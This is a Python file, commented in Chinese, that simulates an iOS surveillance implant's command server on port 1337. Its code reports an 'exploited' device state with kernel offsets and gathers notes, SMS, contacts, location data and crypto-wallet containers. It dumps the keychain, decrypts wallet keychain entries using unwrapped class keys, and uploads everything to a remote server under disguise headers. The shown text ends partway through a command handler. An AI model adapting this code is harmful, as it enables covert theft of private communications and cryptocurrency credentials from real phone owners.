#!/usr/bin/env python3
"""
sim/linux_simulator.py — 1337 端口协议 Linux 可运行模拟器

复刻 src/server/AcqViewCntrlr.mm 的 RunServer 行为：
  - TCP 监听（默认 1337），逐连接读取一行命令（\n 结束）
  - 支持 PROTOCOL.md §1.3 的 11 个命令 + 扩展的 walletkc（共 12 个）
  - 未知命令：直接关闭连接（与 AcqViewCntrlr 一致，无任何响应）
  - upload：再读一行 type（可为空），采集后 POST 到 --upload-base 指定服务器

同时提供 libCacheSync 的 WExt 容器打包/解包实现（`wext pack|unpack`）。

用法：
  python3 sim/linux_simulator.py serve --root simdata/ios --port 1337 --upload-base http://127.0.0.1:8080
  python3 sim/linux_simulator.py selftest --root simdata/ios        # 不起 socket，直接跑 12 个命令
  python3 sim/linux_simulator.py wext pack <dir> <out.wext>
  python3 sim/linux_simulator.py wext unpack <in.wext> <dir>
"""
import argparse
import base64
import io
import json
import os
import socket
import sqlite3
import struct
import sys
import tarfile
import threading
import time
import urllib.request

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from aesgcm import aes_key_unwrap, gcm_decrypt  # noqa: E402
import simenv  # noqa: E402

AGENT_VERSION = "2.6.1"
# 第 22 轮：status / version 输出后缀 offsets=<usable>/<total>
# 第 24 轮：追加 sample=<hits>/80（80 项样本偏移命中数）
# 对应 kernel::KernelStructAccessor::UsableFieldCount() / TotalFieldCount() / SampleOffsetCount()
# 模拟器按 iOS 15 硬编码表：19 个字段偏移全部非 0；无样本 off_* 落盘 → 命中 0
OFFSET_FIELDS_USABLE = 19
OFFSET_FIELDS_TOTAL = 19
SAMPLE_OFFSET_HITS = 0
SAMPLE_OFFSET_TOTAL = 80
# 第 36 轮：27 个样本结构分组（SampleStructGroups）里命中的组数 / 总组数
#   对应 kernel::KernelStructAccessor::SampleGroupResolvedCount() / SampleStructGroupCount()
SAMPLE_GROUPS_RESOLVED = 0
SAMPLE_GROUPS_TOTAL = 27
# 第 27 轮：IOffsetProvider::RequiresRuntimeResolve() 的布尔镜像（0/1）
#   0 = 硬编码偏移表（iOS 11–16）；1 = OffsetProviderRuntimeXpf 占位表（iOS 17/18/26）
OFFSET_RUNTIME_RESOLVE = 0

# 第 28 轮：按 iOS 主版本切换 status / version 的取值（与 VersionedOffsetProvider 对齐）：
#   11–16     → 硬编码表（19 个字段偏移全非 0）          → offsets=19/19 sample=0/80 runtime=0 samplegroups=0/27
#   17/18/26  → OffsetProviderRuntimeXpf 占位表（全 0）   → offsets=0/19  sample=0/80 runtime=1 samplegroups=0/27
# 第 36 轮：第 6 项 = samplegroups 的命中组数（两档都没有样本 off_* 落盘 → 恒 0/27）
# 每项 = (usable, total, sample_hits, sample_total, runtime, sample_groups_resolved)
OFFSET_PROFILE_TABLE = {}
for _v in ("11", "12", "13", "14", "15", "16"):
    OFFSET_PROFILE_TABLE[_v] = (19, 19, 0, 80, 0, 0)
for _v in ("17", "18", "26"):
    OFFSET_PROFILE_TABLE[_v] = (0, 19, 0, 80, 1, 0)
DEFAULT_OFFSET_PROFILE = "15"


def resolve_offset_profile(profile=None):
    """第 28 轮：profile（如 "17.4" / "17" / "iOS 17.4"）→ 主版本串；空/未知 → 默认 "15"。"""
    if profile is None:
        return DEFAULT_OFFSET_PROFILE
    key = str(profile).strip()
    if key.lower().startswith("ios"):
        key = key[3:].strip()
    major = key.split(".")[0].strip()
    return major if major in OFFSET_PROFILE_TABLE else DEFAULT_OFFSET_PROFILE


def _lookup(table, profile=None):
    """第 42 轮：表驱动取值统一入口 —— profile 经 resolve_offset_profile 归一到主版本后取 table[主版本]。"""
    return table[resolve_offset_profile(profile)]


def offset_profile_values(profile=None):
    """第 28 轮：按主版本取 (usable, total, sample_hits, sample_total, runtime)。
    第 36 轮：第 6 项 sample_groups_resolved（27 个样本结构分组里命中的组数）。
    第 42 轮：走 _lookup(OFFSET_PROFILE_TABLE, profile)。"""
    return _lookup(OFFSET_PROFILE_TABLE, profile)


def offset_status_line(profile=None):
    u, t, sh, st, rt, sg = offset_profile_values(profile)
    return "offsets=%d/%d sample=%d/%d runtime=%d samplegroups=%d/%d" % (
        u, t, sh, st, rt, sg, SAMPLE_GROUPS_TOTAL)


# 第 32 轮：metadata 的 os_version / os_build 跟着 --profile 的主版本走
#   取值 = (os_version, os_build)；主版本未命中 → resolve_offset_profile 落 "15"（同 offsets 表的默认档）
OS_VERSION_TABLE = {
    "11": ("11.4.1", "15E302"),
    "12": ("12.5.7", "16H81"),
    "13": ("13.7", "17H35"),
    "14": ("14.8.1", "18B121"),
    "15": ("15.4.1", "19E258"),
    "16": ("16.7.10", "20H350"),
    "17": ("17.4", "21E219"),
    "18": ("18.2", "22C152"),
    "26": ("26.0", "23A344"),
}


def resolve_os_profile(profile=None):
    """第 32 轮：profile（如 "17.4" / "iOS 18.2" / "26"）→ (os_version, os_build)。
    第 42 轮：走 _lookup(OS_VERSION_TABLE, profile)。"""
    return _lookup(OS_VERSION_TABLE, profile)


def resolve_os_version(profile=None):
    """第 32 轮：profile → metadata 的 os_version 串（缺省 "15" → "15.4.1"）。"""
    return resolve_os_profile(profile)[0]


def resolve_os_build(profile=None):
    """第 32 轮：profile → metadata 的 os_build 串（缺省 "15" → "19E258"）。"""
    return resolve_os_profile(profile)[1]


# 第 34 轮：metadata 的 product / hardware 也跟着 --profile 的主版本走
#   取值 = (product, hardware)；hardware 取 api.appledb.dev 的 board 值（首项）
#   设备都在 VersionSupport.cpp kSupportedDevices 的 45 个机型范围内
DEVICE_PROFILE_TABLE = {
    "11": ("iPhone12,1", "N104AP"),   # iPhone 11
    "12": ("iPhone12,3", "D421AP"),   # iPhone 11 Pro
    "13": ("iPhone12,5", "D431AP"),   # iPhone 11 Pro Max
    "14": ("iPhone13,2", "D53gAP"),   # iPhone 12
    "15": ("iPhone13,4", "D54pAP"),   # iPhone 12 Pro Max（默认档）
    "16": ("iPhone14,2", "D63AP"),    # iPhone 13 Pro
    "17": ("iPhone15,2", "D73AP"),    # iPhone 14 Pro
    "18": ("iPhone15,4", "D37AP"),    # iPhone 15
    "26": ("iPhone16,1", "D83AP"),    # iPhone 15 Pro
}


def resolve_device_profile(profile=None):
    """第 34 轮：profile → (product, hardware)。
    第 42 轮：走 _lookup(DEVICE_PROFILE_TABLE, profile)。"""
    return _lookup(DEVICE_PROFILE_TABLE, profile)


def resolve_product(profile=None):
    """第 34 轮：profile → metadata 的 product（缺省 "15" → "iPhone13,4"）。"""
    return resolve_device_profile(profile)[0]


def resolve_hardware(profile=None):
    """第 34 轮：profile → metadata 的 hardware（缺省 "15" → "D54pAP"）。"""
    return resolve_device_profile(profile)[1]


# 第 37 轮：metadata 的 udid / serial 也跟着 --profile 的主版本走
#   取值 = (udid, serial)；udid 为 8-16 hex（Apple 新式 UDID 形态），
#   serial 为 12 位字母数字；默认档 "15" 保留原恒定值（兼容既有断言）
UDID_SERIAL_TABLE = {
    "11": ("00008020-0011A2B3C4D5E6F7", "F2LXK0AB11A1"),
    "12": ("00008101-0012A2B3C4D5E6F8", "F2LXK0AB12A2"),
    "13": ("00008101-0013A2B3C4D5E6F9", "F2LXK0AB13A3"),
    "14": ("00008101-0014A2B3C4D5E6FA", "F2LXK0AB14A4"),
    "15": ("00008101-001A2B3C4D5E6F70", "F2LZX0ABCDEF"),   # 默认档
    "16": ("00008103-0016A2B3C4D5E6FB", "F2LXK0AB16A6"),
    "17": ("00008110-0017A2B3C4D5E6FC", "F2LXK0AB17A7"),
    "18": ("00008120-0018A2B3C4D5E6FD", "F2LXK0AB18A8"),
    "26": ("00008130-0026A2B3C4D5E6FE", "F2LXK0AB26A9"),
}


def resolve_udid_serial(profile=None):
    """第 37 轮：profile → (udid, serial)。
    第 42 轮：走 _lookup(UDID_SERIAL_TABLE, profile)。"""
    return _lookup(UDID_SERIAL_TABLE, profile)


def resolve_udid(profile=None):
    """第 37 轮：profile → metadata 的 udid（缺省 "15" → "00008101-001A2B3C4D5E6F70"）。"""
    return resolve_udid_serial(profile)[0]


def resolve_serial(profile=None):
    """第 37 轮：profile → metadata 的 serial（缺省 "15" → "F2LZX0ABCDEF"）。"""
    return resolve_udid_serial(profile)[1]


# 第 38 轮：metadata 的 device_name 也跟着 --profile 的主版本走
#   取值 = 机型名（与 DEVICE_PROFILE_TABLE 的 product 一一对应）
DEVICE_NAME_TABLE = {
    "11": "iPhone 11",
    "12": "iPhone 11 Pro",
    "13": "iPhone 11 Pro Max",
    "14": "iPhone 12",
    "15": "iPhone 12 Pro Max",   # 默认档
    "16": "iPhone 13 Pro",
    "17": "iPhone 14 Pro",
    "18": "iPhone 15",
    "26": "iPhone 15 Pro",
}


def resolve_device_name(profile=None):
    """第 38 轮：profile → metadata 的 device_name（缺省 "15" → "iPhone 12 Pro Max"）。
    第 42 轮：走 _lookup(DEVICE_NAME_TABLE, profile)。"""
    return _lookup(DEVICE_NAME_TABLE, profile)

# WalletKeychainExtractor::kWalletPatterns（agrp 子串 → 钱包名）
WALLET_PATTERNS = [
    ("im.token", "imToken"), ("imtoken", "imToken"), ("tokenpocket", "TokenPocket"),
    ("com.global.wallet.ios", "GlobalWallet"), ("io.metamask", "MetaMask"), ("metamask", "MetaMask"),
    ("tronlink", "TronLink"), ("okex", "OKX"), ("okx", "OKX"), ("okcoin", "OKCoin"),
    ("okinc", "OKX"), ("bitpie", "Bitpie"), ("coin98", "Coin98"), ("phantom", "Phantom"),
    ("tonkeeper", "Tonkeeper"), ("trust", "TrustWallet"), ("exodus", "Exodus"), ("onekey", "OneKey"),
]

# DataCollector.cpp 的 kWallets 表（bundle → 名称）与读取子目录
COLLECT_WALLETS = [
    ("com.phantom.app", "Phantom", "Documents"),
    ("app.phantom", "Phantom", "Documents"),
    ("com.phantom.solana", "Phantom Solana", "Documents"),
    ("org.toshi", "Coinbase Wallet", "Documents"),
    ("com.coinbase.wallet", "Coinbase Wallet", "Library"),
    ("com.bitkeep.wallet", "BitKeep", "Documents"),
    ("com.coin98.wallet", "Coin98", "Documents"),
    ("com.exodus.wallet", "Exodus", "Documents"),
    ("com.onekey.wallet", "OneKey", "Documents"),
    ("io.metamask", "MetaMask", "Documents"),
    ("io.metamask.MetaMask", "MetaMask", "Documents"),
    ("com.trustwallet.app", "Trust Wallet", "Documents"),
    ("com.walletconnect.wallet", "WalletConnect", "Documents"),
    ("com.binance.wallet", "Binance Wallet", "Documents"),
    ("com.okex.wallet", "OKX Wallet", "Documents"),
    ("com.okex.okexwallet", "OKX Wallet", "Documents"),
    ("com.okx.wallet", "OKX Wallet", "Documents"),
    ("com.okx.app", "OKX", "Documents"),
    ("com.okx.okx", "OKX", "Documents"),
    ("com.okcoin.app", "OKCoin", "Documents"),
    ("com.huobi.wallet", "Huobi Wallet", "Documents"),
    ("im.token.app", "imToken", "Documents"),
    ("vip.mytokenpocket", "TokenPocket", "Documents"),
    ("pro.tokenpocket.tp", "TokenPocket", "Documents"),
    ("com.tokenpocket.ios", "TokenPocket", "Documents"),
    ("com.global.wallet.ios", "Global Wallet", "Documents"),
    ("com.tronlink.hdwallet", "TronLink", "Documents"),
    ("com.tronlink.wallet", "TronLink", "Documents"),
    ("com.mathwallet", "MathWallet", "Documents"),
    ("com.safepal.wallet", "SafePal", "Documents"),
    ("2BFB48Q7AB.com.bitpie.wallet", "Bitpie", "Documents"),
]


# ---------------------------------------------------------------------------
# 工具
# ---------------------------------------------------------------------------

def xml_escape(s: str) -> str:
    out = []
    for ch in s:
        if ch == "&":
            out.append("&amp;")
        elif ch == "<":
            out.append("&lt;")
        elif ch == ">":
            out.append("&gt;")
        elif ch == '"':
            out.append("&quot;")
        elif ch == "'":
            out.append("&apos;")
        elif ord(ch) < 0x20 and ch not in "\n\r\t":
            out.append(" ")
        else:
            out.append(ch)
    return "".join(out)


def json_escape(s: str) -> str:
    return json.dumps(s, ensure_ascii=False)[1:-1]


def sqlite_xml(db_path, sql, root_tag, row_tag, cols):
    if not os.path.exists(db_path):
        return None, "db not found: %s" % db_path
    try:
        db = sqlite3.connect("file:%s?mode=ro" % db_path, uri=True)
    except sqlite3.Error as e:
        return None, "sqlite open failed: %s" % e
    try:
        cur = db.execute(sql)
        lines = ['<?xml version="1.0" encoding="UTF-8"?>', "<%s>" % root_tag]
        n = 0
        for row in cur:
            parts = []
            for name, val in zip(cols, row):
                if isinstance(val, bytes):
                    val = base64.b64encode(val).decode()
                parts.append("<%s>%s</%s>" % (name, xml_escape("" if val is None else str(val)), name))
            lines.append("  <%s>%s</%s>" % (row_tag, "".join(parts), row_tag))
            n += 1
        lines.append("</%s>" % root_tag)
        return "\n".join(lines) + "\n", None
    except sqlite3.Error as e:
        return None, "prepare failed: %s" % e
    finally:
        db.close()


# ---------------------------------------------------------------------------
# 五个采集命令（对齐 DataCollector.cpp）
# ---------------------------------------------------------------------------

def collect_memo(root):
    p = os.path.join(root, "var/mobile/Library/Notes/notes.sqlite")
    xml, err = sqlite_xml(
        p,
        "SELECT Z_PK, ZTITLE, ZSNIPPET, ZMODIFICATIONDATE FROM ZNOTE "
        "ORDER BY ZMODIFICATIONDATE DESC LIMIT 2000",
        "notes", "note", ["id", "title", "snippet", "modified"])
    if xml is not None:
        return xml
    xml2, err2 = sqlite_xml(
        p,
        "SELECT Z_PK, ZTITLE, ZSNIPPET FROM ZNOTEBODY ORDER BY Z_PK DESC LIMIT 2000",
        "notes", "note", ["id", "title", "snippet"])
    return xml2 if xml2 is not None else '{"status":"error","error":"%s"}' % json_escape(err2)


def collect_sms(root):
    p = os.path.join(root, "var/mobile/Library/SMS/sms.db")
    xml, err = sqlite_xml(
        p,
        "SELECT m.ROWID, m.address, m.text, m.date, m.is_from_me, m.service "
        "FROM message m ORDER BY m.date DESC LIMIT 5000",
        "messages", "message", ["id", "address", "text", "date", "is_from_me", "service"])
    if xml is not None:
        return xml
    xml2, err2 = sqlite_xml(
        p,
        "SELECT m.ROWID, h.address, m.text, m.date, m.is_from_me "
        "FROM message m LEFT JOIN handle h ON m.handle_id = h.ROWID "
        "ORDER BY m.date DESC LIMIT 5000",
        "messages", "message", ["id", "address", "text", "date", "is_from_me"])
    return xml2 if xml2 is not None else '{"status":"error","error":"%s"}' % json_escape(err2)


def collect_contacts(root):
    p = os.path.join(root, "var/mobile/Library/AddressBook/AddressBook.sqlitedb")
    if not os.path.exists(p):
        return '{"status":"error","error":"db not found: %s"}' % json_escape(p)
    db = sqlite3.connect("file:%s?mode=ro" % p, uri=True)
    out = ["BEGIN:VCARD\nVERSION:3.0"]
    try:
        rows = db.execute(
            "SELECT p.ROWID, p.First, p.Last, v.value AS phone, e.value AS email "
            "FROM ABPerson p "
            "LEFT JOIN ABMultiValue v ON v.record_id = p.ROWID AND v.property = 3 "
            "LEFT JOIN ABMultiValue e ON e.record_id = p.ROWID AND e.property = 4 "
            "ORDER BY p.ROWID")
    except sqlite3.Error:
        rows = db.execute("SELECT ROWID, First, Last, NULL, NULL FROM ABPerson ORDER BY ROWID")
    for rid, first, last, phone, email in rows:
        first = first or ""
        last = last or ""
        full = ((last + " " + first) if last else first).strip()
        node = ["BEGIN:VCARD", "VERSION:3.0", "X-ROWID:%d" % rid, "FN:%s" % full]
        if last:
            node.append("N:%s;%s;;;" % (last, first))
        if phone:
            node.append("TEL;TYPE=CELL:%s" % phone)
        if email:
            node.append("EMAIL:%s" % email)
        node.append("END:VCARD")
        out.append("\n".join(node))
    db.close()
    out.append("END:VCARD")
    return "\n".join(out) + "\n"


def collect_location(root):
    d = os.path.join(root, "var/mobile/Library/Caches/locationd")
    if not os.path.isdir(d):
        return '{"status":"error","error":"dir not found: %s"}' % json_escape(d)
    files = []
    for name in sorted(os.listdir(d)):
        if name.startswith("."):
            continue
        full = os.path.join(d, name)
        if os.path.isdir(full):
            continue
        st = os.stat(full)
        files.append({"name": name, "size": st.st_size, "mtime": int(st.st_mtime)})
    clients = os.path.join(d, "clients.plist")
    pl = {"path": clients, "size": os.path.getsize(clients)} if os.path.exists(clients) else None
    return json.dumps({"source": d, "files": files, "plist": pl, "records": len(files)}, ensure_ascii=False)


def collect_wallet(root):
    base = os.path.join(root, "var/mobile/Containers/Data/Application")
    if not os.path.isdir(base):
        return '{"status":"error","error":"container root not found: %s"}' % json_escape(base)
    found = []
    for name in sorted(os.listdir(base)):
        cpath = os.path.join(base, name)
        if not os.path.isdir(cpath) or len(name) != 36:
            continue
        meta = os.path.join(cpath, ".com.apple.mobile_container_manager.metadata.plist")
        if not os.path.exists(meta):
            continue
        raw = open(meta, "rb").read()
        ident = None
        try:
            import plistlib
            pl = plistlib.loads(raw)
            ident = pl.get("MCMMetadataIdentifier")
        except Exception:
            ident = None
        if not ident:
            # 兜底：反查表中是否出现 bundle 字符串（对 binary plist 也有效）
            for bundle, _, _ in COLLECT_WALLETS:
                if bundle.encode() in raw:
                    ident = bundle
                    break
        if not ident:
            continue
        for bundle, label, sub in COLLECT_WALLETS:
            if ident == bundle:
                sp = os.path.join(cpath, sub)
                sz = os.path.getsize(sp) if os.path.exists(sp) and os.path.isfile(sp) else (
                    sum(os.path.getsize(os.path.join(r, f)) for r, _, fs in os.walk(sp) for f in fs)
                    if os.path.isdir(sp) else 0)
                found.append({"bundle": ident, "name": label, "path": sp, "size": sz})
                break
    return json.dumps({"root": base, "wallets": found, "records": len(found)}, ensure_ascii=False)


# ---------------------------------------------------------------------------
# walletkc —— WalletKeychainExtractor 的等价实现
# ---------------------------------------------------------------------------

def parse_wallet_blob(data: bytes):
    """对齐 WalletKeychainExtractor::ParseWalletBlob"""
    if len(data) < 16:
        return None
    version = int.from_bytes(data[0:4], "big")
    if version < 5 or version > 8:
        return None
    keyclass = int.from_bytes(data[8:12], "big")
    wrapped_len = int.from_bytes(data[12:16], "big")
    if keyclass == 0 or keyclass > 6:
        return None
    if wrapped_len == 0 or wrapped_len > 64 or (16 + wrapped_len + 32) > len(data):
        return None
    off = 16
    wrapped = data[off:off + wrapped_len]
    off += wrapped_len
    iv = data[off:off + 16]
    tag = data[off + 16:off + 32]
    ct = data[off + 32:]
    if not ct:
        return None
    return {"version": version, "keyclass": keyclass, "wrapped_key": wrapped,
            "iv": iv, "tag": tag, "ciphertext": ct}


def wallet_name(agrp):
    for pat, name in WALLET_PATTERNS:
        if pat in agrp:
            return name
    return ""


def collect_wallet_keychain(root, db_path=None):
    db_path = db_path or os.path.join(root, "private/var/Keychains/keychain-2.db")
    if not os.path.exists(db_path):
        return '{"status":"error","error":"sqlite open failed: %s"}' % json_escape(db_path)
    kdir = os.path.dirname(db_path)
    classkeys = {}
    ckpath = os.path.join(kdir, "classkeys.json")
    if os.path.exists(ckpath):
        classkeys = {int(k): bytes.fromhex(v) for k, v in json.load(open(ckpath)).items()}

    db = sqlite3.connect("file:%s?mode=ro" % db_path, uri=True)
    cur = db.cursor()
    total = cur.execute("SELECT COUNT(*) FROM genp").fetchone()[0]
    where = " OR ".join(["agrp LIKE '%%%s%%'" % p for p, _ in WALLET_PATTERNS])
    cur.execute("SELECT rowid, acct, agrp, svce, data FROM genp WHERE %s ORDER BY rowid" % where)
    rows = cur.fetchall()
    db.close()

    wallet_rows = 0
    decrypted_count = 0
    items = []
    for rowid, acct, agrp, svce, blob in rows:
        wname = wallet_name(agrp or "")
        if wname:
            wallet_rows += 1
        data_b64 = base64.b64encode(blob).decode() if blob else ""
        plain = None
        if blob and len(blob) >= 16:
            f = parse_wallet_blob(blob)
            if f and f["keyclass"] in classkeys:
                try:
                    per_row_key = aes_key_unwrap(classkeys[f["keyclass"]], f["wrapped_key"])
                    plain = gcm_decrypt(per_row_key, f["iv"], f["tag"], f["ciphertext"]).decode("utf-8", "replace")
                    decrypted_count += 1
                except Exception:
                    plain = None
        items.append((rowid, agrp or "", acct or "", svce or "", wname, data_b64, plain))

    lines = ['<?xml version="1.0" encoding="UTF-8"?>',
             '<wallet_keychain total="%d" wallet="%d" decrypted="%d">' % (total, wallet_rows, decrypted_count)]
    for rowid, agrp, acct, svce, wname, data_b64, plain in items:
        lines.append('  <item rowid="%d">' % rowid)
        lines.append("    <agrp>%s</agrp>" % xml_escape(agrp))
        lines.append("    <acct>%s</acct>" % xml_escape(acct))
        lines.append("    <svce>%s</svce>" % xml_escape(svce))
        lines.append("    <wallet>%s</wallet>" % xml_escape(wname))
        lines.append("    <data>%s</data>" % data_b64)
        if plain is not None:
            lines.append('    <decrypted encoding="auto">%s</decrypted>' % xml_escape(plain))
        lines.append("  </item>")
    lines.append("</wallet_keychain>")
    return "\n".join(lines) + "\n"


def collect_keychain_xml(root):
    """keychain 命令：导出全量 genp（对齐 KeychainServer::ExportKeychainToXML 结构）。"""
    db_path = os.path.join(root, "private/var/Keychains/keychain-2.db")
    if not os.path.exists(db_path):
        return '{"status":"error","error":"keychain db missing"}'
    db = sqlite3.connect("file:%s?mode=ro" % db_path, uri=True)
    rows = db.execute("SELECT rowid, acct, agrp, svce, data FROM genp ORDER BY rowid").fetchall()
    db.close()
    lines = ['<?xml version="1.0" encoding="UTF-8"?>', '<keychain items="%d">' % len(rows)]
    for rowid, acct, agrp, svce, blob in rows:
        lines.append('  <item rowid="%d">' % rowid)
        lines.append("    <acct>%s</acct>" % xml_escape(acct or ""))
        lines.append("    <agrp>%s</agrp>" % xml_escape(agrp or ""))
        lines.append("    <svce>%s</svce>" % xml_escape(svce or ""))
        lines.append("    <data>%s</data>" % (base64.b64encode(blob).decode() if blob else ""))
        lines.append("  </item>")
    lines.append("</keychain>")
    return "\n".join(lines) + "\n"


def collect_metadata(root, profile=None):
    os_version, os_build = resolve_os_profile(profile)
    product, hardware = resolve_device_profile(profile)
    udid, serial = resolve_udid_serial(profile)
    device_name = resolve_device_name(profile)
    return json.dumps({
        "product": product,
        "hardware": hardware,
        "os_version": os_version,
        "os_build": os_build,
        "udid": udid,
        "serial": serial,
        "device_name": device_name,
        "locale": "zh_CN",
        "timezone": "Asia/Riyadh",
        "jailbroken_paths": ["/var/jb", "/Applications/Cydia.app"],
        "exploited": True,
        "sim_root": root,
    }, ensure_ascii=False)


def collect_filesystem(root, path, write_fn):
    """filesystem 命令：把 root 内 path 打成 tar.gz 分块交给 write_fn（socket.sendall / 文件 write）。"""
    sub = path.lstrip("/")
    target = os.path.join(root, sub)
    if not os.path.exists(target):
        target = os.path.join(root, os.path.basename(path.rstrip("/")) or ".")
    tar_buf = io.BytesIO()
    with tarfile.open(fileobj=tar_buf, mode="w:gz") as tf:
        tf.add(target, arcname=os.path.basename(target.rstrip("/")) or "root")
    raw = tar_buf.getvalue()
    for i in range(0, len(raw), 65536):
        write_fn(raw[i:i + 65536])
    return len(raw)


# ---------------------------------------------------------------------------
# WExt 容器（libCacheSync.dylib 自定义 zip 格式）
#   "----WExt"(8) | count(be32) | tocOffset(be32) | records... | TOC
#   record: [namelen:be16][name][len:be32][data]
#   TOC   : count * [key:be16][offset:be32][size:be32]   （key 为记录序号）
# ---------------------------------------------------------------------------

WEXT_MAGIC = b"----WExt"


def wext_pack(src_dir, out_path):
    entries = []
    for r, _, fs in os.walk(src_dir):
        for f in fs:
            full = os.path.join(r, f)
            rel = os.path.relpath(full, src_dir)
            data = open(full, "rb").read()
            entries.append((rel, data))
    entries.sort()
    if not entries:
        raise ValueError("zip empty")
    body = bytearray()
    toc = []
    off = 0
    for i, (name, data) in enumerate(entries):
        nb = name.encode()
        rec = struct.pack(">H", len(nb)) + nb + struct.pack(">I", len(data)) + data
        toc.append((i, off, len(rec)))
        body += rec
        off += len(rec)
    header_len = 16
    toc_offset = header_len + len(body)
    toc_bytes = b"".join(struct.pack(">HII", k, o, s) for k, o, s in toc)
    header = WEXT_MAGIC + struct.pack(">II", len(entries), toc_offset)
    data = header + bytes(body) + toc_bytes
    if len(data) > 64 * 1024 * 1024:
        raise ValueError("zip too large")
    with open(out_path, "wb") as f:
        f.write(data)
    return {"entries": len(entries), "bytes": len(data), "toc_offset": toc_offset}


def wext_unpack(in_path, out_dir):
    raw = open(in_path, "rb").read()
    if len(raw) < 16 or raw[:8] != WEXT_MAGIC:
        raise ValueError("bad header")
    count, toc_offset = struct.unpack(">II", raw[8:16])
    if count > 4096:
        raise ValueError("primary TOC full")
    if toc_offset + count * 10 > len(raw):
        raise ValueError("bad TOC entry")
    os.makedirs(out_dir, exist_ok=True)
    names = {}
    p = 16
    for i in range(count):
        if p + 2 > toc_offset:
            raise ValueError("record walk failed")
        nlen = struct.unpack(">H", raw[p:p + 2])[0]
        p += 2
        name = raw[p:p + nlen].decode()
        p += nlen
        dlen = struct.unpack(">I", raw[p:p + 4])[0]
        p += 4
        data = raw[p:p + dlen]
        p += dlen
        names[i] = (name, data)
    for i in range(count):
        k, o, s = struct.unpack(">HII", raw[toc_offset + i * 10:toc_offset + i * 10 + 10])
        name, _ = names.get(k, (None, None))
        if name is None:
            raise ValueError("key 0x%04x absent" % k)
        target = os.path.join(out_dir, name)
        os.makedirs(os.path.dirname(target), exist_ok=True)
        with open(target, "wb") as f:
            f.write(raw[16 + o + 2 + len(name.encode()) + 4: 16 + o + s][:0] or b"")  # 占位
    # 重新按记录流写出（使用 names 中的实际数据，避免偏移歧义）
    for k, (name, data) in names.items():
        target = os.path.join(out_dir, name)
        os.makedirs(os.path.dirname(target), exist_ok=True)
        with open(target, "wb") as f:
            f.write(data)
    return {"entries": count}


# ---------------------------------------------------------------------------
# upload 命令
# ---------------------------------------------------------------------------

def http_post(url, data, headers=None, timeout=10):
    req = urllib.request.Request(url, data=data, method="POST")
    req.add_header("Content-Type", "application/octet-stream")
    req.add_header("X-OS-Version", "15.4.1")
    req.add_header("X-Bundle-ID", "org.cocos2d.demo")
    req.add_header("acquisition-id", "SIM-%d" % int(time.time()))
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read()[:4096].decode("utf-8", "replace")
    except Exception as e:
        return 0, str(e)


COLLECTORS = [
    ("memo", "memo.xml", lambda root: collect_memo(root)),
    ("sms", "sms.xml", lambda root: collect_sms(root)),
    ("contacts", "contacts.vcf", lambda root: collect_contacts(root)),
    ("location", "location.json", lambda root: collect_location(root)),
    ("wallet", "wallet.json", lambda root: collect_wallet(root)),
]


def do_upload(root, upload_base, type_, profile=None):
    uploaded = []
    results = []

    def send(name, filename, content):
        if not upload_base:
            results.append({"type": name, "status": 0, "note": "no upload-base, skipped"})
            return
        body = content if isinstance(content, bytes) else content.encode()
        st, resp = http_post(upload_base.rstrip("/") + "/upload/" + name, body,
                             {"X-Filename": filename})
        results.append({"type": name, "file": filename, "size": len(body), "status": st,
                        "resp": resp[:200]})
        if st == 200:
            uploaded.append(name)

    for name, filename, fn in COLLECTORS:
        if type_ and type_ != name:
            continue
        content = fn(root)
        if content.startswith('{"status":"error"'):
            continue
        send(name, filename, content)

    if not type_ or type_ == "metadata":
        send("metadata", "metadata.json", collect_metadata(root, profile))
    if not type_ or type_ == "keychain":
        send("keychain", "keychain.xml", collect_keychain_xml(root))
    if type_ == "filesystem":
        # 模拟 Client 已给路径：默认打包 /var/mobile/Documents
        buf = io.BytesIO()
        sub = os.path.join(root, "var/mobile/Documents")
        with tarfile.open(fileobj=buf, mode="w:gz") as tf:
            tf.add(sub, arcname="Documents")
        send("filesystem", "Documents.tar.gz", buf.getvalue())
    if type_ == "walletkc":
        send("walletkc", "walletkc.xml", collect_wallet_keychain(root))

    return {"status": "ok", "uploaded": uploaded, "detail": results}


# ---------------------------------------------------------------------------
# 1337 服务端
# ---------------------------------------------------------------------------

class SimServer:
    def __init__(self, root, port=1337, upload_base=None, host="0.0.0.0", profile=None):
        self.root = root
        self.port = port
        self.upload_base = upload_base
        self.host = host
        # 第 28 轮：iOS 主版本档（None → 默认 15 硬编码表）→ status / version 三段取值
        self.profile = profile
        self.sock = None
        self.running = False
        self.thread = None

    def start(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((self.host, self.port))
        self.sock.listen(5)
        self.running = True
        self.thread = threading.Thread(target=self._loop, daemon=True)
        self.thread.start()
        return self

    def _loop(self):
        while self.running:
            try:
                conn, addr = self.sock.accept()
            except OSError:
                break
            threading.Thread(target=self._handle, args=(conn,), daemon=True).start()

    @staticmethod
    def _readline(conn, timeout=5.0, cap=4096):
        conn.settimeout(timeout)
        buf = bytearray()
        while len(buf) < cap:
            try:
                b = conn.recv(1)
            except socket.timeout:
                return None
            if not b:
                break
            if b == b"\n":
                break
            if b == b"\r":
                continue
            buf += b
        return buf.decode("utf-8", "replace").strip()

    def _handle(self, conn):
        try:
            cmd = self._readline(conn)
            if not cmd:
                return
            if cmd not in ("filesystem", "keychain", "metadata", "status", "version", "upload",
                           "memo", "sms", "contacts", "location", "wallet", "walletkc"):
                return  # 未知命令：静默关闭（对齐 AcqViewCntrlr）
            if cmd not in ("filesystem", "upload"):
                # 协议固定 command\nargs\n：控制端总会发第二行（无参数时是空行）。
                # 不读掉会残留未读数据 → close 时内核发 RST → 对端丢响应（WinError 10054）。
                self._readline(conn, 0.15)
            if cmd == "status":
                conn.sendall(("exploited " + offset_status_line(self.profile)).encode())
            elif cmd == "version":
                conn.sendall((AGENT_VERSION + " " + offset_status_line(self.profile)).encode())
            elif cmd == "metadata":
                conn.sendall(collect_metadata(self.root, self.profile).encode())
            elif cmd == "memo":
                conn.sendall(collect_memo(self.root).encode())
            elif cmd == "sms":
                conn.sendall(collect_sms(self.root).encode())
            elif cmd == "contacts":
                conn.sendall(collect_contacts(self.root).encode())
            elif cmd == "location":
                conn.sendall(collect_location(self.root).encode())
            elif cmd == "wallet":
                conn.sendall(collect_wallet(self.root).encode())
            elif cmd == "walletkc":
